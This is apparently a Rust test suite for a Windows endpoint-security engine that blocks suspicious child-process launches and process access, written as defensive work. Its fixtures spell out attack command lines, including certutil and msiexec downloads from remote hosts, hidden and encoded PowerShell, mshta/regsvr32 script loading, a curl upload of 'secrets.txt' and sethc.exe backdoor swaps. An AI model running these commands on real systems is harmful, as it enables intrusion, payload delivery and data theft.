//! Section, library, acceptance-criteria and lint tests (#175).

use std::collections::BTreeMap;

use palisade_core::Mode;

use super::*;
use crate::context::UserContext;

const WORD: &str = r"C:\Program Files\Office\root\WINWORD.EXE";
const CMD: &str = r"C:\Windows\System32\cmd.exe";
const PS: &str = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
const CERTUTIL: &str = r"C:\Windows\System32\certutil.exe";
const BROWSER: &str = r"C:\Program Files\Browser\Application\chrome.exe";

fn img(path: &str) -> ImageFacts {
    ImageFacts::from_path(path)
}

fn launch(parent: &str, child: &str, cmdline: &str) -> LaunchRequest {
    LaunchRequest {
        parent: img(parent),
        child: img(child),
        command_line: Some(cmdline.to_owned()),
        ..LaunchRequest::default()
    }
}

fn default_policy() -> ChildProcessPolicy {
    ChildProcessPolicy::compile(&ChildProcessSection::default()).unwrap()
}

fn library_only(rule: &str, state: RuleState) -> ChildProcessSection {
    ChildProcessSection {
        library: LibrarySelection {
            default_state: Some(RuleState::Off),
            rules: BTreeMap::from([(rule.to_owned(), state)]),
            ..LibrarySelection::default()
        },
        ..ChildProcessSection::default()
    }
}

// --- Acceptance criteria ---------------------------------------------------

#[test]
fn ac1_word_processor_macro_running_cmd_whoami() {
    let req = launch(WORD, CMD, "cmd.exe /c whoami");
    let enforce = default_policy().evaluate(&req);
    assert!(enforce.blocks());
    assert_eq!(
        enforce.source,
        RuleSource::Library {
            rule: "office_to_script_hosts".to_owned()
        }
    );
    assert_eq!(
        enforce.effect(Mode::Enforce),
        Effect::Blocked { kill_parent: false }
    );

    // Audit mode: the same decision is logged, not blocked.
    assert_eq!(enforce.effect(Mode::Audit), Effect::Audited);

    // The rule itself in audit state: never blocks, even in enforce mode.
    let audit =
        ChildProcessPolicy::compile(&library_only("office_to_script_hosts", RuleState::Audit))
            .unwrap()
            .evaluate(&req);
    assert_eq!(audit.action, EntryAction::Audit);
    assert_eq!(audit.effect(Mode::Enforce), Effect::Audited);
}

#[test]
fn ac1_word_processor_chain_through_an_intermediate_process() {
    // WINWORD -> some.exe -> cmd: `any_descendant` on the office rule.
    let mut req = launch(
        r"C:\Users\a\AppData\Local\Temp\some.exe",
        CMD,
        "cmd /c whoami",
    );
    req.ancestors = vec![img(WORD)];
    assert!(default_policy().evaluate(&req).blocks());
}

#[test]
fn ac2_certutil_urlcache_blocked_hashfile_allowed() {
    let p = default_policy();
    for line in [
        "certutil -urlcache -f http://198.51.100.7/a out.exe",
        "certutil.exe /urlcache /split /f http://x/a out.exe",
        "CertUtil \u{2013}URLCache -f http://x/a out.exe",
        "certutil -decode a.b64 out.exe",
    ] {
        let d = p.evaluate(&launch(r"C:\Windows\explorer.exe", CERTUTIL, line));
        assert!(d.blocks(), "{line}");
        assert_eq!(
            d.rule_id.as_deref(),
            Some("lolbin_command_lines/certutil"),
            "{line}"
        );
    }
    let d = p.evaluate(&launch(
        r"C:\Windows\explorer.exe",
        CERTUTIL,
        "certutil -hashfile x SHA256",
    ));
    assert!(!d.blocks());
    assert_eq!(d.action, EntryAction::Allow);
}

#[test]
fn ac2_certutil_through_cmd_segment_is_blocked() {
    let d = default_policy().evaluate(&launch(
        r"C:\Windows\explorer.exe",
        CMD,
        "cmd /c c^e^r^t^u^t^i^l -urlcache -f http://x/a o.exe",
    ));
    assert!(d.blocks());
    assert!(d.shell_segment.is_some());
}

#[test]
fn ac3_browser_native_messaging_launch_is_allowed() {
    let line = r#"C:\Windows\system32\cmd.exe /d /c "C:\Program Files\Vendor\host.exe" chrome-extension://abcdefghijklmnop/ --parent-window=0 < \\.\pipe\chrome.nativeMessaging.in.1a2b > \\.\pipe\chrome.nativeMessaging.out.1a2b"#;
    let d = default_policy().evaluate(&launch(BROWSER, CMD, line));
    assert!(!d.blocks(), "{d:?}");

    // Without the pipes, or with a script host inside, it is blocked.
    let d = default_policy().evaluate(&launch(BROWSER, CMD, r#"cmd.exe /d /c "C:\x\host.exe""#));
    assert!(d.blocks());
    let sneaky = r"cmd.exe /d /c powershell -c iex x < \\.\pipe\chrome.nativeMessaging.in.1";
    let d = default_policy().evaluate(&launch(BROWSER, CMD, sneaky));
    assert!(
        d.blocks(),
        "a script host hidden in a native-messaging line"
    );
    // Not `/d /c`.
    let d = default_policy().evaluate(&launch(
        BROWSER,
        CMD,
        r"cmd.exe /c host.exe < \\.\pipe\chrome.nativeMessaging.in.1",
    ));
    assert!(d.blocks());
}

#[test]
fn ac4_wmi_brokered_powershell_from_office_is_blocked() {
    // The parent is the WMI provider host; the requester is the word processor.
    let mut req = launch(
        r"C:\Windows\System32\wbem\WmiPrvSE.exe",
        PS,
        "powershell.exe -nop -w hidden -c iex x",
    );
    req.requester = Some(BrokeredRequester {
        broker: BrokerKind::Wmi,
        requester: img(WORD),
        ancestors: Vec::new(),
    });
    let d = default_policy().evaluate(&req);
    assert!(d.blocks());
    assert!(d.attributed_to_requester);
    assert_eq!(
        d.source,
        RuleSource::Library {
            rule: "office_to_script_hosts".to_owned()
        }
    );

    // With the WMI rule off and the office rule on, attribution still blocks.
    let mut section = library_only("office_to_script_hosts", RuleState::Enforce);
    section
        .library
        .rules
        .insert("wmi_to_script_hosts".to_owned(), RuleState::Off);
    assert!(
        ChildProcessPolicy::compile(&section)
            .unwrap()
            .evaluate(&req)
            .blocks()
    );

    // Without attribution only the WMI rule can see it.
    req.requester = None;
    let d = ChildProcessPolicy::compile(&section)
        .unwrap()
        .evaluate(&req);
    assert!(!d.blocks());
    let d = default_policy().evaluate(&req);
    assert!(d.blocks());
    assert_eq!(
        d.source,
        RuleSource::Library {
            rule: "wmi_to_script_hosts".to_owned()
        }
    );
}

// --- Library ----------------------------------------------------------------

#[test]
fn library_ids_are_unique_and_versions_valid() {
    let rules = library_rules();
    let mut ids: Vec<&str> = rules.iter().map(|r| r.id).collect();
    ids.sort_unstable();
    ids.dedup();
    assert_eq!(ids.len(), rules.len());
    for r in &rules {
        assert!(library::compare_versions(r.since, LIBRARY_VERSION).is_some_and(|o| o.is_le()));
        assert!(!r.chains.is_empty(), "{}", r.id);
    }
    // Every rule compiles on its own, in every state it allows.
    for r in &rules {
        for state in [RuleState::Off, RuleState::Audit, RuleState::Enforce] {
            ChildProcessPolicy::compile(&library_only(r.id, state)).unwrap();
        }
        let kill =
            ChildProcessPolicy::compile(&library_only(r.id, RuleState::EnforceAndKillParent));
        assert_eq!(kill.is_ok(), r.kill_parent_eligible, "{}", r.id);
    }
}

#[test]
fn library_toggles_are_individual() {
    let req = launch(WORD, CMD, "cmd /c whoami");
    let off = ChildProcessPolicy::compile(&library_only("office_to_script_hosts", RuleState::Off))
        .unwrap();
    assert!(!off.evaluate(&req).blocks());
    let mut section = ChildProcessSection::default();
    section.library.enabled = false;
    assert!(
        !ChildProcessPolicy::compile(&section)
            .unwrap()
            .evaluate(&req)
            .blocks()
    );
}

#[test]
fn kill_parent_state() {
    let p = ChildProcessPolicy::compile(&library_only(
        "office_to_script_hosts",
        RuleState::EnforceAndKillParent,
    ))
    .unwrap();
    let d = p.evaluate(&launch(WORD, PS, "powershell -c x"));
    assert!(d.kills_parent());
    assert_eq!(
        d.effect(Mode::Enforce),
        Effect::Blocked { kill_parent: true }
    );
    assert_eq!(d.effect(Mode::Monitor), Effect::Audited);
}

#[test]
fn pdf_reader_children_except_updater() {
    let reader = r"C:\Program Files\Reader\AcroRd32.exe";
    let p = default_policy();
    assert!(
        p.evaluate(&launch(reader, r"C:\x\anything.exe", "anything"))
            .blocks()
    );
    assert!(
        !p.evaluate(&launch(
            reader,
            r"C:\Program Files\Common\armsvc.exe",
            "armsvc"
        ))
        .blocks()
    );
}

#[test]
fn accessibility_backdoors() {
    let p = default_policy();
    for host in [
        "utilman.exe",
        "sethc.exe",
        "osk.exe",
        "narrator.exe",
        "magnify.exe",
        "winlogon.exe",
    ] {
        let parent = format!(r"C:\Windows\System32\{host}");
        assert!(
            p.evaluate(&launch(&parent, CMD, "cmd.exe")).blocks(),
            "{host}"
        );
        assert!(
            p.evaluate(&launch(&parent, PS, "powershell.exe")).blocks(),
            "{host}"
        );
    }
    // cmd.exe copied over sethc.exe, started by winlogon.
    let mut req = launch(
        r"C:\Windows\System32\winlogon.exe",
        r"C:\Windows\System32\sethc.exe",
        "sethc.exe 211",
    );
    req.child.original_filename = Some("Cmd.Exe".to_owned());
    assert!(p.evaluate(&req).blocks());
    req.child.original_filename = Some("sethc.exe".to_owned());
    assert!(!p.evaluate(&req).blocks());
}

#[test]
fn explorer_lnk_msiexec_remote() {
    let p = default_policy();
    let ex = r"C:\Windows\explorer.exe";
    let msi = r"C:\Windows\System32\msiexec.exe";
    assert!(
        p.evaluate(&launch(ex, msi, "msiexec /i http://x/a.msi /qn"))
            .blocks()
    );
    assert!(
        p.evaluate(&launch(ex, msi, "msiexec.exe -i HTTPS://x/a.msi"))
            .blocks()
    );
    assert!(
        p.evaluate(&launch(ex, msi, "msiexec /i:http://x/a.msi"))
            .blocks()
    );
    assert!(
        p.evaluate(&launch(ex, msi, r"msiexec /i \\host\share\a.msi"))
            .blocks()
    );
    assert!(
        !p.evaluate(&launch(ex, msi, r"msiexec /i C:\x\a.msi"))
            .blocks()
    );
}

#[test]
fn script_host_to_user_writable_binary() {
    let p = default_policy();
    let mshta = r"C:\Windows\System32\mshta.exe";
    assert!(
        p.evaluate(&launch(mshta, r"C:\Users\a\AppData\Roaming\x.exe", "x.exe"))
            .blocks()
    );
    let mut req = launch(mshta, r"D:\odd\x.exe", "x.exe");
    req.child.user_writable = Some(true);
    assert!(p.evaluate(&req).blocks());
    assert!(
        !p.evaluate(&launch(
            mshta,
            r"C:\Windows\System32\notepad.exe",
            "notepad"
        ))
        .blocks()
    );
}

#[test]
fn services_encoded_powershell() {
    let p = default_policy();
    let svc = r"C:\Windows\System32\svchost.exe";
    assert!(
        p.evaluate(&launch(svc, PS, "powershell -enc dwBoAG8AYQBtAGkA"))
            .blocks()
    );
    assert!(
        p.evaluate(&launch(
            svc,
            PS,
            "powershell /EncodedCommand dwBoAG8AYQBtAGkA"
        ))
        .blocks()
    );
    assert!(
        !p.evaluate(&launch(svc, PS, "powershell -File C:\\ops\\a.ps1"))
            .blocks()
    );
}

#[test]
fn lolbin_command_lines() {
    let p = default_policy();
    let ex = r"C:\Windows\explorer.exe";
    assert!(
        p.evaluate(&launch(
            ex,
            r"C:\Windows\System32\mshta.exe",
            "mshta http://x/a.hta"
        ))
        .blocks()
    );
    assert!(
        p.evaluate(&launch(
            ex,
            r"C:\Windows\System32\rundll32.exe",
            r#"rundll32 javascript:"\..\mshtml,RunHTMLApplication ";x"#
        ))
        .blocks()
    );
    assert!(
        p.evaluate(&launch(
            ex,
            r"C:\Windows\System32\regsvr32.exe",
            "regsvr32 /s /n /u /i:http://x/a.sct scrobj.dll"
        ))
        .blocks()
    );
    assert!(
        !p.evaluate(&launch(
            ex,
            r"C:\Windows\System32\regsvr32.exe",
            "regsvr32 /s a.dll"
        ))
        .blocks()
    );
}

// --- Policy entries -----------------------------------------------------------

fn entry(id: &str, action: EntryAction, child: &[&str]) -> ControlEntry {
    ControlEntry::new(id, action, ImageMatch::names(child.iter().copied()))
}

#[test]
fn deny_all_except_with_priorities() {
    let mut a = entry("allow-notepad", EntryAction::Allow, &["notepad.exe"]);
    a.priority = 10;
    let mut d = entry("deny-all-notepad", EntryAction::Deny, &["*"]);
    d.priority = 20;
    let section = ChildProcessSection {
        default: ListMode::DenyAllExcept,
        entries: vec![d, a],
        library: LibrarySelection {
            enabled: false,
            ..LibrarySelection::default()
        },
    };
    let p = ChildProcessPolicy::compile(&section).unwrap();
    let ok = p.evaluate(&launch(WORD, r"C:\Windows\notepad.exe", "notepad"));
    assert_eq!(ok.action, EntryAction::Allow);
    assert_eq!(ok.rule_id.as_deref(), Some("allow-notepad"));
    let no = p.evaluate(&launch(WORD, r"C:\Windows\calc.exe", "calc"));
    assert_eq!(no.rule_id.as_deref(), Some("deny-all-notepad"));

    let section = ChildProcessSection {
        default: ListMode::DenyAllExcept,
        entries: vec![entry("allow-notepad", EntryAction::Allow, &["notepad.exe"])],
        library: LibrarySelection {
            enabled: false,
            ..LibrarySelection::default()
        },
    };
    let p = ChildProcessPolicy::compile(&section).unwrap();
    let d = p.evaluate(&launch(WORD, r"C:\Windows\calc.exe", "calc"));
    assert!(d.blocks());
    assert_eq!(d.source, RuleSource::Default);
}

#[test]
fn policy_allow_does_not_lift_library_rule_unless_it_says_so() {
    let mut allow = entry("allow-cmd", EntryAction::Allow, &["cmd.exe"]);
    let section = ChildProcessSection {
        entries: vec![allow.clone()],
        ..ChildProcessSection::default()
    };
    let req = launch(WORD, CMD, "cmd /c whoami");
    assert!(
        ChildProcessPolicy::compile(&section)
            .unwrap()
            .evaluate(&req)
            .blocks()
    );

    allow.overrides_library = vec!["office_to_script_hosts".to_owned()];
    allow.cmdline_match = Some(CmdlineMatch {
        args_in_order: vec!["/c".to_owned(), r"C:\Corp\macro-helper.bat".to_owned()],
        ..CmdlineMatch::default()
    });
    let section = ChildProcessSection {
        entries: vec![allow],
        ..ChildProcessSection::default()
    };
    let p = ChildProcessPolicy::compile(&section).unwrap();
    assert!(p.evaluate(&req).blocks(), "the exception is narrow");
    let ok = p.evaluate(&launch(WORD, CMD, r"cmd /c C:\Corp\macro-helper.bat"));
    assert!(!ok.blocks());
    assert_eq!(ok.overridden_library_rules, ["office_to_script_hosts"]);
}

#[test]
fn library_audit_does_not_hide_policy_deny() {
    let mut section = library_only("office_to_script_hosts", RuleState::Audit);
    section
        .entries
        .push(entry("deny-cmd", EntryAction::Deny, &["cmd.exe"]));
    let d = ChildProcessPolicy::compile(&section)
        .unwrap()
        .evaluate(&launch(WORD, CMD, "cmd"));
    assert_eq!(d.action, EntryAction::Deny);
    assert_eq!(d.rule_id.as_deref(), Some("deny-cmd"));
}

#[test]
fn depth_immediate_vs_any_descendant() {
    let mut e = entry("no-ps-from-word", EntryAction::Deny, &["powershell.exe"]);
    e.parent_match = Some(ImageMatch::names(["winword.exe"]));
    let mut req = launch(r"C:\x\helper.exe", PS, "powershell");
    req.ancestors = vec![img(WORD)];
    let mk = |e: &ControlEntry| {
        ChildProcessPolicy::compile(&ChildProcessSection {
            entries: vec![e.clone()],
            library: LibrarySelection {
                enabled: false,
                ..LibrarySelection::default()
            },
            ..ChildProcessSection::default()
        })
        .unwrap()
    };
    assert!(!mk(&e).evaluate(&req).blocks());
    e.depth = Depth::AnyDescendant;
    assert!(mk(&e).evaluate(&req).blocks());
}

#[test]
fn user_match_targets_standard_users() {
    let mut e = entry(
        "no-scripts-for-standard-users",
        EntryAction::Deny,
        &["wscript.exe", "cscript.exe"],
    );
    e.user_match = Some(UserMatch {
        admin: Some(false),
        ..UserMatch::default()
    });
    let p = ChildProcessPolicy::compile(&ChildProcessSection {
        entries: vec![e],
        library: LibrarySelection {
            enabled: false,
            ..LibrarySelection::default()
        },
        ..ChildProcessSection::default()
    })
    .unwrap();
    let mut req = launch(
        r"C:\Windows\explorer.exe",
        r"C:\Windows\System32\wscript.exe",
        "wscript a.vbs",
    );
    req.user = UserContext {
        is_admin: Some(false),
        ..UserContext::default()
    };
    assert!(p.evaluate(&req).blocks());
    req.user.is_admin = Some(true);
    assert!(!p.evaluate(&req).blocks());
    req.user.is_admin = None;
    assert!(
        !p.evaluate(&req).blocks(),
        "unknown user facts do not match"
    );
}

#[test]
fn cmdline_regex_contains_and_absent() {
    let mut e = entry("curl-upload", EntryAction::Deny, &["curl.exe"]);
    e.cmdline_match = Some(CmdlineMatch {
        regex: vec![r"(?i)-(T|-upload-file)\b".to_owned()],
        absent: vec!["version".to_owned()],
        ..CmdlineMatch::default()
    });
    let p = ChildProcessPolicy::compile(&ChildProcessSection {
        entries: vec![e],
        library: LibrarySelection {
            enabled: false,
            ..LibrarySelection::default()
        },
        ..ChildProcessSection::default()
    })
    .unwrap();
    let curl = r"C:\Windows\System32\curl.exe";
    assert!(
        p.evaluate(&launch(CMD, curl, "curl -T secrets.txt https://x"))
            .blocks()
    );
    assert!(!p.evaluate(&launch(CMD, curl, "curl https://x")).blocks());
    assert!(
        !p.evaluate(&launch(CMD, curl, "curl -T a https://x --version"))
            .blocks()
    );
}

#[test]
fn uncaptured_command_line_never_satisfies_a_cmdline_test() {
    let mut req = launch(r"C:\Windows\explorer.exe", CERTUTIL, "");
    req.command_line = None;
    assert!(!default_policy().evaluate(&req).blocks());
}

#[test]
fn compile_errors() {
    let bad = |section: ChildProcessSection| ChildProcessPolicy::compile(&section).unwrap_err();
    let e = bad(ChildProcessSection {
        entries: vec![ControlEntry::new(
            "empty",
            EntryAction::Deny,
            ImageMatch::default(),
        )],
        ..ChildProcessSection::default()
    });
    assert!(e.message.contains("empty"), "{e}");
    let e = bad(ChildProcessSection {
        entries: vec![
            entry("a", EntryAction::Deny, &["x.exe"]),
            entry("a", EntryAction::Deny, &["y.exe"]),
        ],
        ..ChildProcessSection::default()
    });
    assert!(e.message.contains("duplicate"), "{e}");
    let mut r = entry("r", EntryAction::Deny, &["x.exe"]);
    r.cmdline_match = Some(CmdlineMatch {
        regex: vec!["(a".to_owned()],
        ..CmdlineMatch::default()
    });
    assert!(
        bad(ChildProcessSection {
            entries: vec![r],
            ..ChildProcessSection::default()
        })
        .message
        .contains("regex")
    );
    let mut r = entry("lookaround", EntryAction::Deny, &["x.exe"]);
    r.cmdline_match = Some(CmdlineMatch {
        regex: vec!["(?=a)".to_owned()],
        ..CmdlineMatch::default()
    });
    bad(ChildProcessSection {
        entries: vec![r],
        ..ChildProcessSection::default()
    });
    let mut o = entry("o", EntryAction::Deny, &["x.exe"]);
    o.overrides_library = vec!["office_to_script_hosts".to_owned()];
    bad(ChildProcessSection {
        entries: vec![o],
        ..ChildProcessSection::default()
    });
    bad(library_only("no_such_rule", RuleState::Enforce));
    bad(library_only(
        "browser_to_script_hosts",
        RuleState::EnforceAndKillParent,
    ));
}

#[test]
fn section_round_trips_through_json() {
    let json = r#"{
        "default": "deny_all_except",
        "entries": [{
            "id": "allow-updater",
            "action": "allow",
            "child_match": { "publisher": "O=Example Corp*", "product": "Updater" },
            "cmdline_match": { "args_in_order": ["/silent"] },
            "user_match": { "admin": false },
            "depth": "any_descendant",
            "priority": 5
        }],
        "library": { "version": "1.0.0", "rules": { "pdf_reader_children": "audit" } }
    }"#;
    let s: ChildProcessSection = serde_json::from_str(json).unwrap();
    assert_eq!(s.default, ListMode::DenyAllExcept);
    assert_eq!(s.entries[0].depth, Depth::AnyDescendant);
    let back: ChildProcessSection =
        serde_json::from_value(serde_json::to_value(&s).unwrap()).unwrap();
    assert_eq!(back, s);
    ChildProcessPolicy::compile(&s).unwrap();
    assert!(serde_json::from_str::<ChildProcessSection>(r#"{"bogus": 1}"#).is_err());
}

// --- app_interaction ------------------------------------------------------------

#[test]
fn app_interaction_open_process_strips_denied_rights() {
    let mut deny_vm = ControlEntry::new(
        "no-injection-into-agent",
        EntryAction::Deny,
        ImageMatch::names(["palisade-agent.exe", "lsass.exe"]),
    );
    deny_vm.operations = vec![
        InteractionOp::VmWrite,
        InteractionOp::VmOperation,
        InteractionOp::CreateThread,
        InteractionOp::Terminate,
    ];
    let p = AppInteractionPolicy::compile(&AppInteractionSection {
        default: ListMode::AllowAllExcept,
        entries: vec![deny_vm],
    })
    .unwrap();
    let mask = model::access::PROCESS_VM_READ
        | model::access::PROCESS_VM_WRITE
        | model::access::PROCESS_CREATE_THREAD
        | 0x0400;
    let src = img(WORD);
    let dst = img(r"C:\Windows\System32\lsass.exe");
    let r = p.evaluate_open_process(mask, &src, &[], &dst, &UserContext::default(), true);
    assert_eq!(r.granted_mask, model::access::PROCESS_VM_READ | 0x0400);
    assert_eq!(r.decisions.len(), 3);
    let audit = p.evaluate_open_process(mask, &src, &[], &dst, &UserContext::default(), false);
    assert_eq!(audit.granted_mask, mask);
}

#[test]
fn app_interaction_ui_input_and_spawn() {
    let mut e = ControlEntry::new(
        "no-input-to-terminal",
        EntryAction::Deny,
        ImageMatch::names(["cmd.exe", "conhost.exe"]),
    );
    e.operations = vec![InteractionOp::SendInput, InteractionOp::PostMessage];
    let p = AppInteractionPolicy::compile(&AppInteractionSection {
        default: ListMode::AllowAllExcept,
        entries: vec![e],
    })
    .unwrap();
    let req = |op| InteractionRequest {
        op,
        source: img(WORD),
        source_ancestors: Vec::new(),
        target: img(CMD),
        target_command_line: None,
        user: UserContext::default(),
    };
    assert!(p.evaluate(&req(InteractionOp::SendInput)).blocks());
    assert!(p.evaluate(&req(InteractionOp::PostMessage)).blocks());
    assert!(!p.evaluate(&req(InteractionOp::Spawn)).blocks());
}

#[test]
fn app_interaction_rejects_kill_parent_and_overrides() {
    let e = ControlEntry::new(
        "k",
        EntryAction::DenyAndKillParent,
        ImageMatch::names(["x.exe"]),
    );
    assert!(
        AppInteractionPolicy::compile(&AppInteractionSection {
            entries: vec![e],
            ..AppInteractionSection::default()
        })
        .is_err()
    );
    let mut e = ControlEntry::new("o", EntryAction::Allow, ImageMatch::names(["x.exe"]));
    e.overrides_library = vec!["office_to_script_hosts".to_owned()];
    assert!(
        AppInteractionPolicy::compile(&AppInteractionSection {
            entries: vec![e],
            ..AppInteractionSection::default()
        })
        .is_err()
    );
    let mut e = ControlEntry::new("ops", EntryAction::Deny, ImageMatch::names(["x.exe"]));
    e.operations = vec![InteractionOp::Spawn];
    assert!(
        ChildProcessPolicy::compile(&ChildProcessSection {
            entries: vec![e],
            ..ChildProcessSection::default()
        })
        .is_err()
    );
}

#[test]
fn access_mask_decoding() {
    assert_eq!(
        InteractionOp::from_access_mask(0x1F_FFFF),
        [
            InteractionOp::Terminate,
            InteractionOp::VmRead,
            InteractionOp::VmWrite,
            InteractionOp::VmOperation,
            InteractionOp::CreateThread,
        ]
    );
    assert!(InteractionOp::from_access_mask(0x1000).is_empty());
}

// --- Lint -------------------------------------------------------------------------

fn codes(w: &[LintWarning]) -> Vec<LintCode> {
    w.iter().map(|w| w.code).collect()
}

#[test]
fn lint_broad_allow_any_descendant() {
    let mut e = entry("allow-everything", EntryAction::Allow, &["*"]);
    e.depth = Depth::AnyDescendant;
    let w = lint_child_process(&ChildProcessSection {
        entries: vec![e],
        ..ChildProcessSection::default()
    });
    assert!(
        codes(&w).contains(&LintCode::BroadAllowAnyDescendant),
        "{w:?}"
    );
}

#[test]
fn lint_other_warnings() {
    let mut cmd_only = entry("allow-by-cmdline", EntryAction::Allow, &["*"]);
    cmd_only.parent_match = Some(ImageMatch::names(["winword.exe"]));
    cmd_only.cmdline_match = Some(CmdlineMatch {
        contains: vec!["safe".to_owned()],
        ..CmdlineMatch::default()
    });
    let kill = entry("kill-broad", EntryAction::DenyAndKillParent, &["*"]);
    let mut off = entry("off", EntryAction::Deny, &["x.exe"]);
    off.enabled = false;
    let section = ChildProcessSection {
        default: ListMode::DenyAllExcept,
        entries: vec![kill, off],
        library: LibrarySelection {
            version: Some("9.0.0".to_owned()),
            rules: BTreeMap::from([("office_to_script_hosts".to_owned(), RuleState::Off)]),
            ..LibrarySelection::default()
        },
    };
    let w = codes(&lint_child_process(&section));
    for c in [
        LintCode::BroadKillParent,
        LintCode::DisabledEntry,
        LintCode::DenyAllWithoutAllows,
        LintCode::LibraryRuleOff,
        LintCode::LibraryVersionNewer,
    ] {
        assert!(w.contains(&c), "{c:?} in {w:?}");
    }
    let w = codes(&lint_child_process(&ChildProcessSection {
        entries: vec![cmd_only],
        library: LibrarySelection {
            enabled: false,
            ..LibrarySelection::default()
        },
        ..ChildProcessSection::default()
    }));
    assert!(w.contains(&LintCode::AllowByCommandLineOnly));
    assert!(w.contains(&LintCode::LibraryOff));
}

#[test]
fn lint_shadowed_entries() {
    let mut first = entry("deny-all", EntryAction::Deny, &["*"]);
    first.priority = 1;
    let later = entry("deny-cmd", EntryAction::Deny, &["cmd.exe"]);
    let w = lint_app_interaction(&AppInteractionSection {
        default: ListMode::AllowAllExcept,
        entries: vec![later, first],
    });
    assert_eq!(codes(&w), [LintCode::Shadowed]);
    assert_eq!(w[0].entry.as_deref(), Some("deny-cmd"));
}

#[test]
fn lint_quiet_on_defaults() {
    assert!(lint_child_process(&ChildProcessSection::default()).is_empty());
    assert!(lint_app_interaction(&AppInteractionSection::default()).is_empty());
}
